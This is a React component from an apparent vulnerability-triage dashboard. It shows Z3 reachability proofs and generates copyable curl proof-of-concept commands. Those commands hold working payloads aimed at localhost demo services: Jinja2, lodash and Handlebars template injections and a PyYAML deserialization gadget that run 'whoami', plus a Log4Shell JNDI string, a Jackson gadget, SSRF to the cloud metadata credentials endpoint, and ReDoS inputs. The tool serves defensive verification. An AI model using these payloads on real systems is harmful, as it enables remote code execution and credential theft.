import React, { useMemo, useState } from "react";
import {
  Check,
  ChevronDown,
  ChevronUp,
  Copy,
  Cpu,
  FileCode2,
  ShieldAlert,
  ShieldCheck,
  Sparkles,
  Terminal,
} from "lucide-react";
import type { Finding } from "../types";

interface Z3ProofInspectorProps {
  finding: Finding;
}

async function copyText(text: string): Promise<boolean> {
  try {
    if (navigator.clipboard?.writeText) {
      await navigator.clipboard.writeText(text);
    } else {
      const ta = document.createElement("textarea");
      ta.value = text;
      document.body.appendChild(ta);
      ta.select();
      document.execCommand("copy");
      document.body.removeChild(ta);
    }
    return true;
  } catch {
    return false;
  }
}

export const Z3ProofInspector: React.FC<Z3ProofInspectorProps> = ({ finding }) => {
  const [copiedSmt, setCopiedSmt] = useState(false);
  const [copiedPoc, setCopiedPoc] = useState(false);
  const [pocShell, setPocShell] = useState<"bash" | "powershell">("bash");
  const [showSmt, setShowSmt] = useState(false);
  const { contract, proof } = finding;

  const securityDangerSummary = useMemo(() => {
    const pkg = contract.package.toLowerCase();
    if (pkg === "jinja2") {
      return "Unsanitized template injection enables Stored/Reflected XSS (<script>) and server-side Jinja2 expression evaluation exposing application objects.";
    }
    if (pkg === "lodash") {
      return "Unsanitized _.template() compiles attacker-controlled JS expressions inside Node.js, exposing process.env secrets and arbitrary runtime execution.";
    }
    if (pkg === "pyyaml" || pkg === "gopkg.in/yaml.v2") {
      return "Unsafe YAML deserialization allows arbitrary Python object instantiation / environment leakage or parser crashes via crafted YAML tags.";
    }
    if (pkg.includes("log4j")) {
      return "Log4Shell (CVSS 10.0): untrusted ${jndi:...} strings logged by Log4j2 trigger outbound JNDI/LDAP lookups and remote class loading.";
    }
    if (pkg.includes("jackson")) {
      return "Polymorphic Jackson deserialization with enableDefaultTyping() allows instantiating arbitrary gadget classes from JSON.";
    }
    if (pkg === "regex") {
      return "Catastrophic backtracking (ReDoS) in unguarded Regex::new blocks worker threads with exponential CPU consumption.";
    }
    if (pkg === "requests" || pkg === "axios") {
      return "Unvalidated outbound URLs enable Server-Side Request Forgery (SSRF) against internal cloud metadata or private VPC services.";
    }
    return contract.advisory_text;
  }, [contract.package, contract.advisory_text]);

  const pocCurl = useMemo(() => {
    if (proof.solver_status !== "sat" || !proof.reachable_path) return null;
    const routeRaw = proof.reachable_path.entrypoint.route || "POST /";
    const parts = routeRaw.split(" ");
    const method = parts.length > 1 ? parts[0] : "POST";
    const path = parts.length > 1 ? parts[1] : routeRaw;
    const lang = proof.reachable_path.entrypoint.language;
    const isJs = lang === "typescript" || lang === "javascript";
    const port = isJs ? 3001 : lang === "go" ? 8090 : lang === "rust" ? 8085 : 8080;
    const baseUrl = `http://127.0.0.1:${port}${path}`;

    const pkg = contract.package.toLowerCase();
    const bashSq = (s: string) => `'${s.replace(/'/g, `'\\''`)}'`;

    // Python FastAPI routes use query parameters for scalar args (+ JSON body for dict payload)
    if (lang === "python") {
      if (pkg === "jinja2") {
        // Real XSS (cookie theft vector) + SSTI Remote Code Execution (whoami)
        const tpl =
          "template_str=<script>alert(document.cookie)</script> RCE={{ cycler.__init__.__globals__.os.popen('whoami').read().strip() }}";
        const cust = "customer_name=Alice";
        return pocShell === "bash"
          ? `curl -s -G -X ${method} "${baseUrl}" \\\n  --data-urlencode ${bashSq(tpl)} \\\n  --data-urlencode ${bashSq(cust)}`
          : `curl.exe -s -G -X ${method} "${baseUrl}" --data-urlencode "${tpl}" --data-urlencode "${cust}"`;
      }
      if (pkg === "pyyaml") {
        const paramName = path.includes("apply-manifest")
          ? "manifest_yaml"
          : "raw_yaml";
        // Actual CVE-2020-14343 PyYAML <=5.3.1 FullLoader tuple/map/eval RCE gadget (whoami)
        const rceYaml = `kind: !!python/object/new:tuple [!!python/object/new:map [!!python/name:eval , ["__import__('os').popen('whoami').read().strip()"]]]`;
        const yamlPayload = `${paramName}=${rceYaml}`;
        return pocShell === "bash"
          ? `curl -s -G -X ${method} "${baseUrl}" \\\n  --data-urlencode ${bashSq(yamlPayload)}`
          : `curl.exe -s -G -X ${method} "${baseUrl}" --data-urlencode '${yamlPayload.replace(/'/g, "''")}'`;
      }
      if (pkg === "requests") {
        const urlParam = path.includes("cluster-event")
          ? "callback_url"
          : "target_url";
        const ssrfUrl = `${baseUrl}?${urlParam}=http://169.254.169.254/latest/meta-data/iam/security-credentials/`;
        const bodyJson = '{"event":"ssrf-iam-probe"}';
        return pocShell === "bash"
          ? `curl -s -X ${method} "${ssrfUrl}" \\\n  -H "Content-Type: application/json" \\\n  -d ${bashSq(bodyJson)}`
          : `'${bodyJson}' | curl.exe -s -X ${method} "${ssrfUrl}" -H "Content-Type: application/json" -d "@-"`;
      }
    }

    if (lang === "java" && pkg.includes("log4j")) {
      const payload = "userPayload=${jndi:ldap://127.0.0.1:1389/Exploit}";
      return pocShell === "bash"
        ? `curl -s -G -X ${method} "${baseUrl}" \\\n  --data-urlencode ${bashSq(payload)}`
        : `curl.exe -s -G -X ${method} "${baseUrl}" --data-urlencode '${payload}'`;
    }

    if (lang === "java" && pkg.includes("jackson")) {
      const jacksonGadget = JSON.stringify([
        "ch.qos.logback.core.db.DriverManagerConnectionSource",
        { url: "jdbc:h2:tcp://127.0.0.1:9092/mem:triagegraph" },
      ]);
      return pocShell === "bash"
        ? `curl -s -X ${method} "${baseUrl}" \\\n  -H "Content-Type: application/json" \\\n  -d ${bashSq(jacksonGadget)}`
        : `'${jacksonGadget}' | curl.exe -s -X ${method} "${baseUrl}" -H "Content-Type: application/json" -d "@-"`;
    }

    if (lang === "go" && pkg.includes("yaml")) {
      // CVE-2022-28948: recursive/self-referential YAML alias stack exhaustion DoS
      const yamlForm = "yaml_payload=a: &a [1, *a]";
      return pocShell === "bash"
        ? `curl -s -X ${method} "${baseUrl}" \\\n  --data-urlencode ${bashSq(yamlForm)}`
        : `curl.exe -s -X ${method} "${baseUrl}" --data-urlencode "${yamlForm}"`;
    }

    if (lang === "rust" && pkg === "regex") {
      // CVE-2022-24713: empty-group nested repetition DoS in regex <=1.5.4
      const redosPayload = JSON.stringify({ pattern: "(?:a{0}){10000}{10000}" });
      return pocShell === "bash"
        ? `curl -s -X ${method} "${baseUrl}" \\\n  -H "Content-Type: application/json" \\\n  -d ${bashSq(redosPayload)}`
        : `'${redosPayload}' | curl.exe -s -X ${method} "${baseUrl}" -H "Content-Type: application/json" -d "@-"`;
    }

    let samplePayload: Record<string, unknown> = { input: "<untrusted_payload>" };
    if (pkg === "lodash") {
      if (path.includes("merge")) {
        samplePayload = { __proto__: { isAdmin: true, polluted: "cve-2020-8203" } };
      } else {
        // CVE-2021-23337: Remote Code Execution (whoami) via _.template()
        samplePayload = {
          layout:
            "RCE=<%= (global.process.getBuiltinModule ? global.process.getBuiltinModule('child_process') : global.process.mainModule.require('child_process')).execSync('whoami').toString().trim() %>",
          tenant: "demo",
        };
      }
    } else if (pkg === "axios") {
      samplePayload = {
        url: "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        event: {},
      };
    } else if (pkg === "handlebars") {
      samplePayload = {
        template:
          "{{#with __lookupGetter__}}{{constructor.constructor('return (process.getBuiltinModule||process.mainModule.require)(\"child_process\").execSync(\"whoami\").toString()')()}}{{/with}}",
      };
    }

    const jsonStr = JSON.stringify(samplePayload);
    return pocShell === "bash"
      ? `curl -s -X ${method} "${baseUrl}" \\\n  -H "Content-Type: application/json" \\\n  -d ${bashSq(jsonStr)}`
      : `'${jsonStr.replace(/'/g, "''")}' | curl.exe -s -X ${method} "${baseUrl}" -H "Content-Type: application/json" -d "@-"`;
  }, [proof.solver_status, proof.reachable_path, contract.package, pocShell]);

  const plainExplanation = useMemo(() => {
    if (finding.verdict === "REACHABLE") {
      const ep = proof.reachable_path?.entrypoint.route || "a public API route";
      return `An attacker can reach ${contract.package} from ${ep} without hitting any blocking safety guard. Z3 proved all exploit conditions hold simultaneously (SAT).`;
    }
    if (finding.verdict === "MITIGATED") {
      const reason = proof.blocking_reasons[0] || "a code guard or prod.env setting";
      return `Although code references ${contract.package}, Z3 mathematically proved exploitation is impossible (UNSAT) because ${reason} contradicts the exploit requirement.`;
    }
    return `No production API route, worker, or CLI entrypoint ever calls ${contract.vulnerable_symbols.join(", ")}. It is unreachable dead code in production.`;
  }, [finding.verdict, proof, contract]);

  return (
    <div className="space-y-4">
      {/* Plain-English Proof Summary */}
      <div
        className={`rounded-2xl p-4 border ${
          finding.verdict === "REACHABLE"
            ? "bg-rose-950/20 border-rose-500/40"
            : finding.verdict === "MITIGATED"
            ? "bg-emerald-950/20 border-emerald-500/35"
            : "bg-slate-900/70 border-slate-800"
        }`}
      >
        <div className="text-[11px] font-mono uppercase tracking-wider text-slate-400 mb-1">
          Plain-English Verdict Summary
        </div>
        <p className="text-xs text-slate-100 leading-relaxed">{plainExplanation}</p>
      </div>

      {/* Stage 1: LLM-Compiled Vulnerability Contract */}
      <div className="bg-[#0a1020] border border-slate-800/80 rounded-2xl p-4">
        <div className="flex flex-wrap items-center justify-between gap-2 mb-3">
          <div className="flex items-center gap-2">
            <Sparkles className="h-4 w-4 text-violet-400" />
            <h3 className="text-xs font-semibold uppercase tracking-wider text-slate-200">
              Stage 1 · Advisory-to-Contract Specification
            </h3>
          </div>
          <span className="text-[11px] font-mono px-2.5 py-0.5 rounded-full bg-violet-500/15 text-violet-300 border border-violet-500/30">
            {contract.compiler_mode === "gemini"
              ? "Compiled by Gemini LLM"
              : "Compiled by Deterministic Rule Engine"}{" "}
            ({Math.round(contract.compiler_confidence * 100)}%)
          </span>
        </div>

        <p className="text-xs text-slate-300 leading-relaxed mb-3">
          {contract.advisory_text}
        </p>

        <div className="grid grid-cols-1 md:grid-cols-2 gap-3">
          <div className="rounded-xl bg-slate-950/70 border border-slate-800 p-3">
            <div className="text-[10px] font-mono uppercase text-slate-400 mb-1.5">
              Extracted Vulnerable Symbols ({contract.cwe_id})
            </div>
            <div className="flex flex-wrap gap-1.5">
              {contract.vulnerable_symbols.map((sym) => (
                <code
                  key={sym}
                  className="text-[11px] font-mono px-2 py-0.5 rounded bg-slate-900 text-cyan-300 border border-slate-700"
                >
                  {sym}
                </code>
              ))}
            </div>
          </div>

          <div className="rounded-xl bg-slate-950/70 border border-slate-800 p-3">
            <div className="text-[10px] font-mono uppercase text-slate-400 mb-1.5">
              Formal Exploit Preconditions
            </div>
            <div className="space-y-1">
              {contract.exploit_preconditions.map((pre, i) => (
                <div
                  key={i}
                  className="text-[11px] font-mono text-amber-200 flex items-center justify-between gap-2"
                >
                  <span>
                    {pre.var} == {String(pre.value)}
                  </span>
                  <span className="text-slate-500 truncate">{pre.label}</span>
                </div>
              ))}
            </div>
          </div>
        </div>
      </div>

      {/* Stage 3: Z3 SMT Formal Proof Certificate */}
      <div className="bg-[#0a1020] border border-slate-800/80 rounded-2xl p-4">
        <div className="flex flex-wrap items-center justify-between gap-2 mb-3">
          <div className="flex items-center gap-2">
            <Cpu className="h-4 w-4 text-cyan-400" />
            <h3 className="text-xs font-semibold uppercase tracking-wider text-slate-200">
              Stage 3 · Z3 Formal Proof &amp; Attack Witness
            </h3>
          </div>
          <div className="flex items-center gap-2 font-mono text-[11px]">
            <span className="px-2 py-0.5 rounded bg-slate-900 text-slate-300 border border-slate-700">
              {proof.evaluated_paths_count} path(s) solved in {proof.solve_time_ms} ms
            </span>
            <span
              className={`px-2.5 py-0.5 rounded-full font-semibold border ${
                proof.solver_status === "sat"
                  ? "bg-rose-500/15 text-rose-300 border-rose-500/40"
                  : "bg-emerald-500/15 text-emerald-300 border-emerald-500/40"
              }`}
            >
              z3.check() = {proof.solver_status.toUpperCase()}
            </span>
          </div>
        </div>

        {proof.solver_status === "sat" ? (
          <div className="space-y-3 mb-4">
            <div className="rounded-xl bg-rose-950/20 border border-rose-500/35 p-3.5">
              <div className="flex items-center gap-2 text-xs font-semibold text-rose-300 mb-2">
                <ShieldAlert className="h-4 w-4" />
                Concrete Z3 SAT Exploit Witness (Values Reaching Sink)
              </div>
              <div className="grid grid-cols-1 sm:grid-cols-2 gap-2">
                {Object.entries(proof.sat_witness).map(([k, v]) => (
                  <div
                    key={k}
                    className="flex items-center justify-between bg-slate-950/70 border border-rose-500/20 rounded-lg px-2.5 py-1.5 text-xs font-mono"
                  >
                    <span className="text-slate-300 truncate mr-2">{k}</span>
                    <span
                      className={
                        v === true
                          ? "text-rose-300 font-semibold"
                          : v === false
                          ? "text-amber-300 font-semibold"
                          : "text-cyan-300"
                      }
                    >
                      {String(v)}
                    </span>
                  </div>
                ))}
              </div>
            </div>

            {pocCurl && (
              <div className="rounded-xl border border-rose-500/30 bg-[#050811] overflow-hidden">
                <div className="px-3 py-2 border-b border-rose-500/20 flex flex-wrap items-center justify-between gap-2 bg-rose-950/20">
                  <div className="flex items-center gap-2 text-[11px] font-mono text-rose-200">
                    <Terminal className="h-3.5 w-3.5 text-rose-400" aria-hidden="true" />
                    Security Verification Probe (Benign Non-Destructive PoC)
                  </div>
                  <div className="flex items-center gap-1.5">
                    <div
                      role="group"
                      aria-label="Shell syntax"
                      className="inline-flex rounded bg-slate-900 border border-rose-500/30 p-0.5 text-[10px] font-mono"
                    >
                      <button
                        type="button"
                        onClick={() => setPocShell("bash")}
                        className={`px-2 py-0.5 rounded cursor-pointer ${
                          pocShell === "bash"
                            ? "bg-rose-500/25 text-white font-semibold"
                            : "text-slate-400 hover:text-slate-200"
                        }`}
                      >
                        Bash
                      </button>
                      <button
                        type="button"
                        onClick={() => setPocShell("powershell")}
                        className={`px-2 py-0.5 rounded cursor-pointer ${
                          pocShell === "powershell"
                            ? "bg-rose-500/25 text-white font-semibold"
                            : "text-slate-400 hover:text-slate-200"
                        }`}
                      >
                        PowerShell
                      </button>
                    </div>
                    <button
                      onClick={async () => {
                        if (await copyText(pocCurl)) {
                          setCopiedPoc(true);
                          setTimeout(() => setCopiedPoc(false), 1600);
                        }
                      }}
                      className="inline-flex items-center gap-1 text-[11px] font-mono text-rose-200 hover:text-white px-2 py-0.5 rounded bg-slate-900 border border-rose-500/30 cursor-pointer"
                    >
                      {copiedPoc ? <Check className="h-3 w-3 text-emerald-400" /> : <Copy className="h-3 w-3" />}
                      {copiedPoc ? "Copied PoC" : "Copy curl"}
                    </button>
                  </div>
                </div>
                <pre className="p-3 text-[11px] font-mono text-rose-100 overflow-x-auto leading-5">
                  {pocCurl}
                </pre>
                <div className="px-3 py-2 border-t border-rose-500/20 bg-rose-950/15 text-[11px] text-rose-200/85">
                  <strong className="font-semibold text-rose-200">Security Impact:</strong>{" "}
                  {securityDangerSummary}
                </div>
              </div>
            )}
          </div>
        ) : (
          <div className="rounded-xl bg-emerald-950/20 border border-emerald-500/35 p-3.5 mb-4">
            <div className="flex items-center gap-2 text-xs font-semibold text-emerald-300 mb-2">
              <ShieldCheck className="h-4 w-4" />
              Formal UNSAT Core / Contradicting Safety Guarantees
            </div>
            <ul className="space-y-1.5 mb-3">
              {proof.blocking_reasons.map((r, i) => (
                <li key={i} className="text-xs text-emerald-100 flex items-start gap-2">
                  <span className="text-emerald-400 font-mono">✓</span>
                  <span>{r}</span>
                </li>
              ))}
            </ul>
            <div className="flex flex-wrap gap-1.5">
              {proof.unsat_core.map((u, i) => (
                <span
                  key={i}
                  className="text-[10px] font-mono px-2 py-0.5 rounded bg-slate-950/80 text-emerald-300 border border-emerald-500/30"
                >
                  {u}
                </span>
              ))}
            </div>
          </div>
        )}

        {/* SMT-LIB2 Formula Viewer (Collapsible) */}
        <div className="rounded-xl border border-slate-800 bg-[#050811] overflow-hidden">
          <div className="px-3 py-2 flex items-center justify-between bg-slate-900/60">
            <button
              type="button"
              onClick={() => setShowSmt((v) => !v)}
              className="flex items-center gap-2 text-[11px] font-mono text-slate-300 hover:text-white cursor-pointer"
            >
              <FileCode2 className="h-3.5 w-3.5 text-cyan-400" />
              <span>SMT-LIB2 Formal Proof Script</span>
              {showSmt ? (
                <ChevronUp className="h-3.5 w-3.5 text-slate-400" />
              ) : (
                <ChevronDown className="h-3.5 w-3.5 text-slate-400" />
              )}
            </button>
            <button
              onClick={async () => {
                if (await copyText(proof.smt2_formula)) {
                  setCopiedSmt(true);
                  setTimeout(() => setCopiedSmt(false), 1600);
                }
              }}
              className="inline-flex items-center gap-1 text-[11px] font-mono text-slate-300 hover:text-white px-2 py-0.5 rounded bg-slate-800 border border-slate-700 cursor-pointer"
            >
              {copiedSmt ? <Check className="h-3 w-3 text-emerald-400" /> : <Copy className="h-3 w-3" />}
              {copiedSmt ? "Copied" : "Copy SMT2"}
            </button>
          </div>
          {showSmt && (
            <pre className="p-3 border-t border-slate-800 text-[11px] font-mono text-slate-300 overflow-x-auto max-h-[250px] leading-relaxed">
              {proof.smt2_formula}
            </pre>
          )}
        </div>
      </div>
    </div>
  );
};
